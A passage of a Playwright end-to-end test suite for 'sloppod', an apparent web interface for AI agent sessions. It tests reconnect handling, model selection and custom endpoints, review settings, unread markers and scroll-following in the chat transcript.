    const link = Object.assign(document.createElement('a'), { href: '/work' });
    document.body.append(link);
    link.click();
  });
  await expect(page).toHaveTitle('Work · sloppod');
  await expect.poll(() => loads.count).toBe(1);
  await expect(page.getByText('Internal Error')).toBeHidden();
});

test("SvelteKit's own entry missing on a replica reloads once too", async ({ page }) => {
  const loads = pageLoads(page);
  // Every request for it from the first load, its preload as well as its import.
  await page.route(/\/_app\/immutable\/entry\/app\.[^/]*\.js$/, (route) =>
    loads.count === 1 ? route.fulfill({ status: 404 }) : route.continue(),
  );
  await page.goto('/settings');
  await expect(page.getByTestId('settings-group-defaults-heading')).toBeVisible();
  await expect.poll(() => loads.count).toBe(2);
});

test('code still missing after the reload shows the error rather than reloading again', async ({ page }) => {
  const loads = pageLoads(page);
  const error = await errorPage(page);
  await page.route(ROUTE_CODE, (route) => route.fulfill({ status: 404 }));
  await page.goto('/settings');
  await expect(page.getByText('Internal Error')).toBeVisible();
  await expect.poll(() => loads.count).toBe(2);
  expect(error.shown).toBe(true);
});

test('a message written while reconnecting is sent once the connection is back', async ({ page }) => {
  await createSession(page, 'Reconnect me in sloppod');
  await finishTurn(page);

  await page.request.post('/_mock/drop?for=3000');
  await expect(page.getByTestId('composer-hint')).toHaveText("Reconnecting… messages send once it's back.");
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Written offline');
  await box.press('Enter');
  await expect(box).toHaveValue('');
  await expect(page.getByTestId('unsent-message')).toContainText('Written offline');

  await expect(userMessages(page).filter({ hasText: 'Written offline' })).toHaveCount(1, { timeout: 15_000 });
  await expect(page.getByTestId('unsent-messages')).toBeHidden();
});

test('a message written while the reconnect finishes loading is sent too', async ({ page }) => {
  await createSession(page, 'Reconnect me in sloppod');
  await finishTurn(page);

  // The socket comes back at once, but reading the session takes 3 s: the session loads and the view stays
  // reconnecting meanwhile.
  await page.request.post('/_mock/drop?slow=3000');
  await expect(page.getByTestId('composer-hint')).toHaveText("Reconnecting… messages send once it's back.");
  await page.waitForTimeout(500);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Written while loading');
  await box.press('Enter');
  await expect(page.getByTestId('unsent-message')).toContainText('Written while loading');

  await expect(userMessages(page).filter({ hasText: 'Written while loading' })).toHaveCount(1, { timeout: 15_000 });
  await expect(page.getByTestId('unsent-messages')).toBeHidden();
});

test('switches the model of a session', async ({ page, context }) => {
  const sent: string[] = [];
  page.on('websocket', (socket) => socket.on('framesent', ({ payload }) => sent.push(String(payload))));
  const id = await createSession(page, 'Switch models in sloppod');
  const select = page.getByTestId('model-select');
  await expect(select).toContainText('Default · Sonnet');

  const other = await context.newPage();
  await other.goto(`/sessions/${id}`);
  await expect(other.getByTestId('model-select')).toContainText('Default · Sonnet');

  await select.getByRole('combobox').click();
  // The default option says which model it currently is.
  await expect(page.getByRole('option', { name: 'Default · Sonnet' })).toBeVisible();
  await page.getByRole('option', { name: 'Opus' }).click();
  await expect(select).toContainText('Opus');
  expect(sent.some((frame) => frame.includes('"session/set_config_option"') && frame.includes('"opus"'))).toBe(true);
  expect(sent.some((frame) => frame.includes('"session/set_mode"'))).toBe(false);

  // Another viewer follows along, and the choice survives a reload.
  await expect(other.getByTestId('model-select')).toContainText('Opus');
  await page.reload();
  await expect(page.getByTestId('model-select')).toContainText('Opus');
});

test('saves the default model for new sessions', async ({ page }) => {
  const defaults = page.getByTestId('session-defaults');
  async function choose(name: string) {
    await page.goto('/settings');
    await defaults.getByRole('combobox', { name: 'Model' }).click();
    await page.getByRole('option', { name, exact: true }).click();
    await defaults.getByRole('button', { name: 'Save' }).click();
    await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();
  }

  await choose('Haiku');
  await page.reload();
  await expect(defaults.getByRole('combobox', { name: 'Model' })).toContainText('Haiku');

  await createSession(page, 'Use my default model in sloppod');
  await expect(page.getByTestId('model-select')).toContainText('Haiku');

  await choose('Agent default');
  await page.reload();
  await expect(defaults.getByRole('combobox', { name: 'Model' })).toContainText('Agent default');
});

test("an endpoint added in settings offers its models wherever a model is chosen", async ({ page }) => {
  await page.goto('/settings');
  const endpoints = page.getByTestId('credentials-endpoint');
  await endpoints.getByRole('button', { name: 'Add endpoint' }).click();
  await endpoints.getByLabel('Name', { exact: true }).fill('litellm');
  await endpoints.getByLabel('Base URL').fill('http://litellm.ai.svc.cluster.local:4000/');
  await endpoints.getByLabel('Models').fill('qwen3-coder, glm-5');
  await endpoints.getByLabel('Key', { exact: true }).fill('sk-litellm');
  await endpoints.getByRole('button', { name: 'Save' }).click();
  await expect(endpoints.getByTestId('credential')).toContainText('litellm');
  try {
    // The default model and the one sub-sessions run on can be one of its models.
    const defaults = page.getByTestId('session-defaults');
    await page.reload();
    await defaults.getByRole('combobox', { name: 'Model', exact: true }).click();
    await expect(page.getByRole('option', { name: 'glm-5 (litellm)' })).toBeVisible();
    await page.keyboard.press('Escape');
    await defaults.getByRole('combobox', { name: 'Sub-sessions' }).click();
    await expect(page.getByRole('option', { name: 'qwen3-coder (litellm)' })).toBeVisible();
    await page.keyboard.press('Escape');

    // A running session can be moved onto one, and back; a move applies at the next message.
    const sent: string[] = [];
    page.on('websocket', (socket) => socket.on('framesent', ({ payload }) => sent.push(String(payload))));
    await createSession(page, 'Try another model in sloppod');
    const select = page.getByTestId('model-select');
    await select.getByRole('combobox').click();
    await page.getByRole('option', { name: 'qwen3-coder (litellm)' }).click();
    await expect(select).toContainText('qwen3-coder (litellm)');
    await expect(page.getByTestId('model-pending')).toHaveText('Applies to your next message');
    expect(sent.some((frame) => frame.includes('"session/set_config_option"') && frame.includes('endpoint:'))).toBe(true);
    await page.reload();
    await expect(page.getByTestId('model-select')).toContainText('qwen3-coder (litellm)');
    await expect(page.getByTestId('model-pending')).toBeVisible();
    await page.getByRole('textbox', { name: 'Prompt' }).fill('Now on qwen');
    await page.keyboard.press('Enter');
    await expect(page.getByTestId('model-pending')).toHaveCount(0);
    await expect(page.getByTestId('model-select')).toContainText('qwen3-coder (litellm)');

    // On it, the choices are Claude's models and the endpoints', not Claude's aliases with the endpoint's model behind.
    await page.getByTestId('model-select').getByRole('combobox').click();
    await expect(page.getByRole('option', { name: 'qwen3-coder (opus)' })).toHaveCount(0);
    await expect(page.getByRole('option', { name: 'glm-5 (litellm)' })).toBeVisible();
    await page.getByRole('option', { name: 'Opus' }).click();
    await expect(page.getByTestId('model-select')).toContainText('Opus');
    await expect(page.getByTestId('model-pending')).toBeVisible();
  } finally {
    const listed: { id: string; kind: string }[] = await (await page.request.get('/api/v1/credentials')).json();
    for (const { id } of listed.filter((c) => c.kind === 'endpoint')) await page.request.delete(`/api/v1/credentials/${id}`);
  }
});

test('saves a model id the agent does not list', async ({ page }) => {
  const defaults = page.getByTestId('session-defaults');
  await page.goto('/settings');
  await defaults.getByRole('combobox', { name: 'Model' }).click();
  await page.getByRole('option', { name: 'Other…', exact: true }).click();
  await defaults.getByRole('textbox', { name: 'Model id' }).fill('claude-mythos-5-1');
  await defaults.getByRole('button', { name: 'Save' }).click();
  await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();

  await page.reload();
  await expect(defaults.getByRole('combobox', { name: 'Model' })).toContainText('Other…');
  await expect(defaults.getByRole('textbox', { name: 'Model id' })).toHaveValue('claude-mythos-5-1');
  const settings: { model: string } = await (await page.request.get('/api/v1/settings')).json();
  expect(settings.model).toBe('claude-mythos-5-1');
  await page.request.put('/api/v1/settings', { data: { model: null } });
});

test('requires review by default, or per session', async ({ page }) => {
  const defaults = page.getByTestId('session-defaults');
  const policy = defaults.getByRole('combobox', { name: 'Review by Codex' });
  async function choose(name: string) {
    await page.goto('/settings');
    await policy.click();
    await page.getByRole('option', { name, exact: true }).click();
    await defaults.getByRole('button', { name: 'Save' }).click();
    await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();
  }

  await choose('Always, for pull requests');
  await page.reload();
  await expect(policy).toContainText('Always, for pull requests');
  const id = await createSession(page, 'Get my changes reviewed in sloppod');
  const review = async () => (await (await page.request.get(`/api/v1/sessions/${id}`)).json()).review;
  expect(await review()).toBe('required');

  await (await sessionDetails(page)).getByRole('button', { name: 'Stop requiring review' }).click();
  await expect.poll(review).toBe('off');
  await expect((await sessionDetails(page)).getByRole('button', { name: 'Require review by Codex' })).toBeVisible();

  await choose('Only when the agent asks');
});

test('queues messages while the agent starts', async ({ page }) => {
  const first = 'slow start: add backoff in sloppod';
  await createSession(page, first);

  // The first message is recorded straight away, before the agent is up.
  await expect(userMessages(page).filter({ hasText: first })).toHaveCount(1);
  await expect(phase(page)).toHaveAttribute('data-phase', 'starting');
  await expect(page.getByTestId('activity')).toHaveText('Starting the agent…');
  await expect(page.getByTestId('composer-hint')).toHaveText('The agent is starting; messages are queued.');

  const second = 'Also add a test for it';
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill(second);
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(userMessages(page).filter({ hasText: second })).toHaveCount(1);
  await expect(box).toHaveValue('');

  // Both run as one turn once the agent is up.
  await expect(permissionCard(page)).toBeVisible({ timeout: 20_000 });
  await finishTurn(page);
  await expect(page.getByTestId('composer-hint')).toBeHidden();
});

test('follows new output while the reader is at the bottom, across a reconnect', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  await createSession(page, 'Give me a long answer in sloppod');
  const end = page.getByText('The end.');
  await expect(end).toBeInViewport({ timeout: 20_000 });

  await page.request.post('/_mock/drop');
  await expect(page.getByTestId('reconnecting')).toBeHidden();
  await expect(end).toBeInViewport();

  // Scrolling up stops the following; new output then leaves the view where it is.
  const scroller = page.getByTestId('transcript-scroller');
  const scrollTop = () => scroller.evaluate((element) => element.scrollTop);
  await wheelUp(page);
  await expect(end).not.toBeInViewport();
  // This session is longer than one page, and up here the page before comes in by itself; what it puts above the reader
  // moves the scroll for a few frames as it settles, so both are waited for before what's measured below.
  await expect(page.getByTestId('history-start')).toBeVisible();
  const kept = await settledScroll(page);
  await page.request.post('/_mock/say?text=One%20more%20thing.');
  await expect(page.getByText('One more thing.')).toBeAttached();
  expect(await scrollTop()).toBe(kept);

  // So does dragging the scrollbar, however long the drag is held before it moves.
  await scroller.evaluate((element) => element.scrollTo({ top: element.scrollHeight }));
  // The view has noticed it's at the bottom before more output arrives.
  await expect(page.getByRole('button', { name: 'Scroll to the latest message' })).toBeHidden();
  await page.request.post('/_mock/say?text=Back%20at%20the%20bottom.');
  await expect(page.getByText('Back at the bottom.')).toBeInViewport();
  // A scrollbar drag scrolls with the pointer held and no wheel, touch or key.
  await page.getByText('Back at the bottom.').hover();
  await page.mouse.down();
  await page.waitForTimeout(1500);
  await scroller.evaluate((element) => element.scrollTo({ top: 0 }));
  const dragged = await scrollTop();
  await page.request.post('/_mock/say?text=Still%20held.');
  await expect(page.getByText('Still held.')).toBeAttached();
  expect(await scrollTop()).toBe(dragged);
  await page.mouse.up();
  await expect(page.getByText('Still held.')).not.toBeInViewport();
});

/** Waits for the runtime to have the session's read position beyond `seq`, as the UI reports it a moment after reading. */
async function readPosition(page: Page, id: string, above = 0) {
  let seq = 0;
  await expect
    .poll(
      async () => {
        const session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
        seq = session.read_seq ?? 0;
        return seq;
      },
      { timeout: 15_000 },
    )
    .toBeGreaterThan(above);
  return seq;
}

/** Waits for the runtime to have the session's last reply read, or a session parked or settled stays listed as unread. */
async function readReply(page: Page, id: string) {
  await expect
    .poll(
      async () => {
        const session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
        return (session.read_seq ?? 0) >= (session.reply_seq ?? 0);
      },
      { timeout: 15_000 },
    )
    .toBe(true);
}

const LONG_SAY = Array.from({ length: 12 }, (_, line) => `line ${line}`).join('%0A%0A');

test('marks where the reader left off, and opens there, on this device or another', { tag: '@scroll' }, async ({ page, context }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const divider = page.getByTestId('unread-divider');
  // Everything is read at the bottom: no bar, and the position is kept.
  await expect(divider).toHaveCount(0);
  const read = await readPosition(page, id);

  // Scrolled up, new output arrives under the bar.
  await page.getByText('The end.').hover();
  await page.mouse.wheel(0, -2000);
  await expect(page.getByText('The end.')).not.toBeInViewport();
  await page.request.post(`/_mock/say?text=Unread%20first.%0A%0A${LONG_SAY}`);
  await page.request.post(`/_mock/say?text=Unread%20last.%0A%0A${LONG_SAY}`);
  await expect(page.getByText('Unread last.')).toBeAttached();
  await expect(divider).toHaveCount(1);
  const dividerTop = (await divider.boundingBox())!.y;
  const firstTop = (await page.getByText('Unread first.').boundingBox())!.y;
  expect(dividerTop).toBeLessThan(firstTop);
  // Nothing past what was read has been reported.
  expect(await readPosition(page, id)).toBe(read);

  // A reload starts at the bar, with what comes before it in view too, not at the bottom.
  await page.reload();
  await expect(divider).toBeInViewport();
  await expect(page.getByText('Unread first.')).toBeInViewport();
  await expect(page.getByText('Unread last.')).not.toBeInViewport();
  await expect(page.getByText('The end.')).toBeInViewport();

  // So does another device: the position is the user's, not the browser's.
  const phone = await context.newPage();
  await phone.setViewportSize({ width: 500, height: 500 });
  await phone.goto(page.url());
  await expect(phone.getByTestId('unread-divider')).toBeInViewport();
  await expect(phone.getByText('Unread last.')).not.toBeInViewport();

  // Reading to the end takes the bar away, and moves the position on for both.
  await page.getByText('Unread first.').hover();
  // A wheel event scrolls a page at most in some browsers (Firefox), so it takes as many as it takes to reach the very
  // end: the bar goes within a few lines of it, but the last message is only read once it's all in view.
  const scroller = page.getByTestId('transcript-scroller');
  await expect(async () => {
    await page.mouse.wheel(0, 5000);
    const gap = await scroller.evaluate((element) => element.scrollHeight - element.scrollTop - element.clientHeight);
    expect(gap).toBeLessThan(2);
  }).toPass();
  await expect(divider).toHaveCount(0);
  const moved = await readPosition(page, id, read);
  await phone.reload();
  await expect(phone.getByText('line 11', { exact: true }).last()).toBeInViewport();
  await expect(phone.getByTestId('unread-divider')).toHaveCount(0);
  expect(await readPosition(phone, id)).toBe(moved);
  await phone.close();
});

const plan = (status: string) => ({
  sessionUpdate: 'plan',
  entries: [{ content: 'Check the unread marker', priority: 'medium', status }],
});

test('an update to a row already read does not mark the rows after it read', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const read = await readPosition(page, id);

  // A plan and a long message come in while scrolled up; the reader scrolls to the plan, which is then updated: the
  // update falls after the message in the log, though the message isn't in view.
  await page.getByText('The end.').hover();
  await page.mouse.wheel(0, -2000);
  await expect(page.getByText('The end.')).not.toBeInViewport();
  await page.request.post('/_mock/update', { data: plan('pending') });
  // Well over the height of the view, so that scrolling to it can't take all of it in, whatever the browser's fonts.
  const longer = Array.from({ length: 30 }, (_, line) => `line ${line}`).join('%0A%0A');
  await page.request.post(`/_mock/say?text=Below%20the%20plan.%0A%0A${longer}`);
  await expect(page.getByText('Below the plan.')).toBeAttached();
  // Scroll to the message first, so it's laid out at its size, then back up to the plan above it.
  await page.getByText('Below the plan.').scrollIntoViewIfNeeded();
  await page.getByTestId('plan').scrollIntoViewIfNeeded();
  await expect(page.getByTestId('plan')).toBeInViewport({ ratio: 1 });
  await expect(page.getByText('line 29', { exact: true }).last()).not.toBeInViewport();
  await page.request.post('/_mock/update', { data: plan('completed') });
  await readPosition(page, id, read);

  // The message is still unread, wherever the plan's update falls.
  await page.reload();
  await expect(page.getByTestId('unread-divider')).toBeAttached();
  const divider = (await page.getByTestId('unread-divider').boundingBox())!.y;
  expect(divider).toBeLessThan((await page.getByText('Below the plan.').boundingBox())!.y);
});

const messageChunk = (text: string) => ({
  sessionUpdate: 'agent_message_chunk',
  messageId: 'grows',
  content: { type: 'text', text },
});
const readCall = (toolCallId: string) => ({
  sessionUpdate: 'tool_call',
  toolCallId,
  title: `Read ${toolCallId}.md`,
  kind: 'read',
  status: 'completed',
});

test('more of a message that was read is unread', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const first = await readPosition(page, id);
  await page.request.post('/_mock/update', { data: messageChunk('The start of it.') });
  await expect(page.getByText('The start of it.')).toBeInViewport();
  await readPosition(page, id, first);

  await page.getByText('The start of it.').hover();
  await page.mouse.wheel(0, -2000);
  await expect(page.getByText('The start of it.')).not.toBeInViewport();
  await page.request.post('/_mock/update', { data: messageChunk(' And the rest.') });
  await expect(page.getByTestId('unread-divider')).toHaveCount(1);

  // Reloaded, the view opens at the message, not at the bottom.
  await page.reload();
  await expect(page.getByTestId('unread-divider')).toBeInViewport();
  await expect(page.getByText('The start of it. And the rest.')).toBeInViewport();
});

test('a tool call added to a run that was read is unread', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const first = await readPosition(page, id);
  await page.request.post('/_mock/update', { data: readCall('first') });
  await page.request.post('/_mock/update', { data: readCall('second') });
  await expect(page.getByTestId('tool-fold')).toBeInViewport();
  await readPosition(page, id, first);

  await page.getByTestId('tool-fold').hover();
  await page.mouse.wheel(0, -2000);
  await expect(page.getByTestId('tool-fold')).not.toBeInViewport();
  await page.request.post('/_mock/update', { data: readCall('third') });
  await expect(page.getByTestId('unread-divider')).toHaveCount(1);

  await page.reload();
  await expect(page.getByTestId('unread-divider')).toBeInViewport();
  await expect(page.getByTestId('tool-fold')).toBeInViewport();
});

test('reads what an item grew by in place, at the bottom', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const first = await readPosition(page, id);

  // A word more on the line of a short message changes no size and moves no scroll.
  const chunk = (text: string) => ({
    sessionUpdate: 'agent_message_chunk',
    messageId: 'same-height',
    content: { type: 'text', text },
  });
  await page.request.post('/_mock/update', { data: chunk('Hi') });
  await expect(page.getByText('Hi', { exact: true })).toBeInViewport();
  const second = await readPosition(page, id, first);
  await page.request.post('/_mock/update', { data: chunk('!') });
  await expect(page.getByText('Hi!', { exact: true })).toBeInViewport();
  await readPosition(page, id, second);

  await page.reload();
  await expect(page.getByText('Hi!', { exact: true })).toBeInViewport();
  await expect(page.getByTestId('unread-divider')).toHaveCount(0);
});

test('jumping to the latest message from the unread bar goes on following the bottom', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const read = await readPosition(page, id);
  await page.getByText('The end.').hover();
  await page.mouse.wheel(0, -2000);
  await expect(page.getByText('The end.')).not.toBeInViewport();
  await page.request.post(`/_mock/say?text=Unread%20one.%0A%0A${LONG_SAY}`);
  await expect(page.getByTestId('unread-divider')).toHaveCount(1);
  expect(await readPosition(page, id)).toBe(read);

  await page.reload();
  await expect(page.getByTestId('unread-divider')).toBeInViewport();
  await page.getByRole('button', { name: 'Scroll to the latest message' }).click();
  await expect(page.getByText('line 11', { exact: true }).last()).toBeInViewport();
  await expect(page.getByTestId('unread-divider')).toHaveCount(0);
  // The view follows the bottom again, and stays there.
  await page.request.post('/_mock/say?text=Followed.');
  await expect(page.getByText('Followed.')).toBeInViewport();
  await readPosition(page, id, read);
});

test('a read position that failed to save is sent again', async ({ page }) => {
  let attempts = 0;
  await page.route('**/api/v1/sessions/*/read', (route) => {
    attempts++;
    return attempts === 1 ? route.fulfill({ status: 500, body: 'unavailable' }) : route.continue();
  });
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  // With nothing more to read, so nothing to prompt another report but the retry itself.
  await readPosition(page, id);
  expect(attempts).toBeGreaterThan(1);
});

test('the end of the chat stays in view as the message box grows and shrinks', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  await createSession(page, 'Give me a long answer in sloppod');
  const end = page.getByText('The end.');
  await expect(end).toBeInViewport({ ratio: 1, timeout: 20_000 });
  const box = page.getByRole('textbox', { name: 'Prompt' });

  // Following the bottom, the view stays there as the box takes more room, and as it gives it back.
  await box.click();
  for (const line of ['one', 'two', 'three', 'four']) {
    await box.pressSequentially(line);
    await page.keyboard.press('Shift+Enter');
  }
  await expect(end).toBeInViewport({ ratio: 1 });
  await box.fill('one\ntwo\nthree\nfour\nfive\nsix');
  await expect(end).toBeInViewport({ ratio: 1 });
  await box.fill('');
  await expect(end).toBeInViewport({ ratio: 1 });

  // Scrolled up, what the reader was looking at stays where it is.
  const scroller = page.getByTestId('transcript-scroller');
  await end.hover();
  await page.mouse.wheel(0, -300);
  await expect(end).not.toBeInViewport();
  const top = () => scroller.evaluate((element) => element.scrollTop);
  const kept = await top();
  await box.fill('one\ntwo\nthree\nfour');
  await expect.poll(top).toBe(kept);
});

test('a scroll event that comes with the message box growing does not stop the view following the bottom', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  await createSession(page, 'Give me a long answer in sloppod');
  const end = page.getByText('The end.');
  await expect(end).toBeInViewport({ ratio: 1, timeout: 20_000 });
  // The reader has just wheeled at the bottom, so their scrolling counts as recent, and the browser reports a scroll as
  // the box grows, before the view has been put back, as Firefox does.
  await page.evaluate(() => {
    const box = document.querySelector('textarea')!;
    const scroller = document.querySelector('[data-testid="transcript-scroller"]')!;
    scroller.dispatchEvent(new WheelEvent('wheel', { deltaY: 100 }));
    // The box taking more room, at once, so the view is shorter by the time the scroll is reported.
    box.style.minHeight = '190px';
    void scroller.clientHeight;
    scroller.dispatchEvent(new Event('scroll'));
  });
  await expect(end).toBeInViewport({ ratio: 1 });
  // Still following: new output scrolls into view.
  await page.request.post('/_mock/say?text=More%20output.');
  await expect(page.getByText('More output.')).toBeInViewport({ ratio: 1 });
});

test('opened at the unread bar, the end of the chat stays in view as the message box grows', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const read = await readPosition(page, id);
  await page.getByText('The end.').hover();
  await page.mouse.wheel(0, -2000);
  await expect(page.getByText('The end.')).not.toBeInViewport();
  await page.request.post('/_mock/say?text=Just%20one%20line.');
  await expect(page.getByTestId('unread-divider')).toHaveCount(1);
  expect(await readPosition(page, id)).toBe(read);

  await page.reload();
  const last = page.getByText('Just one line.');
  await expect(page.getByTestId('unread-divider')).toBeInViewport();
  await expect(last).toBeInViewport({ ratio: 1 });
  await page.getByRole('textbox', { name: 'Prompt' }).fill('one\ntwo\nthree\nfour');
  await expect(last).toBeInViewport({ ratio: 1 });
});

/** Makes the page look as if the reader isn't there: in a background tab, or in a window that isn't the focused one. */
async function leave(page: Page, how: 'hidden' | 'unfocused') {
  await page.evaluate((how) => {
    if (how === 'hidden') {
      Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'hidden' });
      document.dispatchEvent(new Event('visibilitychange'));
    } else {
      document.hasFocus = () => false;
      window.dispatchEvent(new Event('blur'));
    }
  }, how);
}

async function comeBack(page: Page, how: 'hidden' | 'unfocused') {
  await page.evaluate((how) => {
    if (how === 'hidden') {
      Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'visible' });
      document.dispatchEvent(new Event('visibilitychange'));
    } else {
      document.hasFocus = () => true;
      window.dispatchEvent(new Event('focus'));
    }
  }, how);
}

for (const how of ['hidden', 'unfocused'] as const) {
  test(`a page that is ${how} follows the output but doesn't read it, and marks it read once the reader is back`, { tag: '@scroll' }, async ({ page }) => {
    await page.setViewportSize({ width: 1000, height: 500 });
    const id = await createSession(page, 'Give me a long answer in sloppod');
    await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
    const read = await readPosition(page, id);
    const divider = page.getByTestId('unread-divider');
    await expect(divider).toHaveCount(0);

    // Output comes in while nobody is looking: the view follows it, and nothing is read.
    await leave(page, how);
    await page.request.post('/_mock/say?text=While%20you%20were%20away.');
    await expect(page.getByText('While you were away.')).toBeInViewport({ ratio: 1 });
    await expect(divider).toHaveCount(1);
    await page.waitForTimeout(2500);
    expect((await (await page.request.get(`/api/v1/sessions/${id}`)).json()).read_seq).toBe(read);

    // Back, the latest is there with the bar above what came in meanwhile, for a moment...
    await comeBack(page, how);
    await expect(page.getByText('While you were away.')).toBeInViewport({ ratio: 1 });
    await expect(divider).toHaveCount(1);
    // ...and read once the reader has been there for a bit, which the other devices hear of.
    await expect(divider).toHaveCount(0);
    await readPosition(page, id, read);
  });
}

test('a session nobody has read yet, opened where nobody is looking, shows what came in as unread', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const response = await page.request.post('/api/v1/sessions', { data: { prompt: 'Give me a long answer in sloppod' } });
  const { id } = await response.json();
  expect((await (await page.request.get(`/api/v1/sessions/${id}`)).json()).read_seq).toBeUndefined();
  // Opened in a background tab, before the first read report.
  await page.addInitScript(() => {
    Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'hidden' });
  });
  await page.goto(`/sessions/${id}`);
  await expect(page.getByText('The end.')).toBeAttached({ timeout: 20_000 });
  const divider = page.getByTestId('unread-divider');
  await expect(divider).toHaveCount(1);
  await page.waitForTimeout(2500);
  expect((await (await page.request.get(`/api/v1/sessions/${id}`)).json()).read_seq).toBeUndefined();

  await page.request.post('/_mock/say?text=Still%20unread.');
  await expect(page.getByText('Still unread.')).toBeAttached();
  await expect(divider).toHaveCount(1);

  // Looked at, it's read.
  await comeBack(page, 'hidden');
  await expect(divider).toHaveCount(0);
  await readPosition(page, id);
});

test('sending a message scrolls the chat to it, and so does scrolling the session list past its end', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1280, height: 500 });
  await createSession(page, 'Give me a long answer in sloppod');
  const end = page.getByText('The end.');
  await expect(end).toBeInViewport({ timeout: 20_000 });
  const scroller = page.getByTestId('transcript-scroller');
  const scrollTop = () => scroller.evaluate((element) => element.scrollTop);

  // Once the list has nowhere left to scroll (it may have a lot of sessions in it), the wheel goes on to the chat, either way.
  await end.hover();
  await page.mouse.wheel(0, -2000);
  await expect(end).not.toBeInViewport();
  const up = await scrollTop();
  await page.getByTestId('sidebar').hover();
  await expect
    .poll(async () => {
      await page.mouse.wheel(0, 300);
      return scrollTop();
    })
    .toBeGreaterThan(up);
  const down = await scrollTop();
  // Back up through the list, however long it is, to its top; then the wheel goes on to the chat.
  await page.mouse.wheel(0, -100_000);
  await expect
    .poll(async () => {
      await page.mouse.wheel(0, -200);
      return scrollTop();
    })
    .toBeLessThan(down);

  // A message sent from up there is scrolled to.
  await page.request.post('/_mock/say?text=Unseen.');
  await expect(page.getByText('Unseen.')).toBeAttached();
  await expect(page.getByText('Unseen.')).not.toBeInViewport();
  const message = 'Where did that go?';
  await page.getByRole('textbox', { name: 'Prompt' }).fill(message);
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(userMessages(page).filter({ hasText: message })).toBeInViewport();
});

/** Opens a session whose log is longer than one page of history: the latest in the transcript, the rest below it. */
async function openLongHistory(page: Page) {
  await page.setViewportSize({ width: 1000, height: 500 });
  const prompt = 'Write a long history in sloppod';
  await createSession(page, prompt);
  await expect(page.getByText('The end.')).toBeVisible({ timeout: 20_000 });
  await page.reload();
  await expect(page.getByText('The end.')).toBeVisible();
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(0);
  return prompt;
}

/**
 * Scrolls the chat by the reader's wheel. A wheel event scrolls a page at most in some browsers (Firefox), so what the
 * wheel asks for is scrolled here — the chat itself, by as much as the wheel said — rather than left to the browser.
 */
async function wheelBy(page: Page, by: number) {
  const scroller = page.getByTestId('transcript-scroller');
  await scroller.hover();
  await scroller.evaluate((element, by) => {
    element.dispatchEvent(new WheelEvent('wheel', { deltaY: by, deltaMode: 0, bubbles: true }));
    element.scrollBy(0, by);
  }, by);
}

/** Reads up to the top of the chat. */
const wheelUp = (page: Page) => wheelBy(page, -100_000);

/**
 * The chat's scroll position once it has stopped moving: a page landing above the reader, rows settling as they come
 * near (#446), or a session being shown again all move it for a few frames (#485, #93).
 */
async function settledScroll(page: Page) {
  const scroller = page.getByTestId('transcript-scroller');
  return scroller.evaluate(
    (element) =>
      new Promise<number>((resolve) => {
        let last = element.scrollTop;
        let height = element.scrollHeight;
        let still = 0;
        const frame = () => {
          const same = element.scrollTop === last && element.scrollHeight === height;
          still = same ? still + 1 : 0;
          last = element.scrollTop;
          height = element.scrollHeight;
          if (still >= 6) return resolve(last);
          requestAnimationFrame(frame);
        };
        requestAnimationFrame(frame);
      }),
  );
}

test('reading up brings in the earlier history by itself, with no click', { tag: '@scroll' }, async ({ page }) => {
  const prompt = await openLongHistory(page);
  await expect(page.getByRole('button', { name: 'Load earlier messages' })).toHaveCount(0);

  await wheelUp(page);
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
});

test('the row the reader is looking at stays put as the earlier page goes in above it', { tag: '@scroll' }, async ({ page }) => {
  const prompt = await openLongHistory(page);
  // The message the reader is in, found by its words rather than by its place: the page that goes in joins the same
  // message, its own start being what was missing.
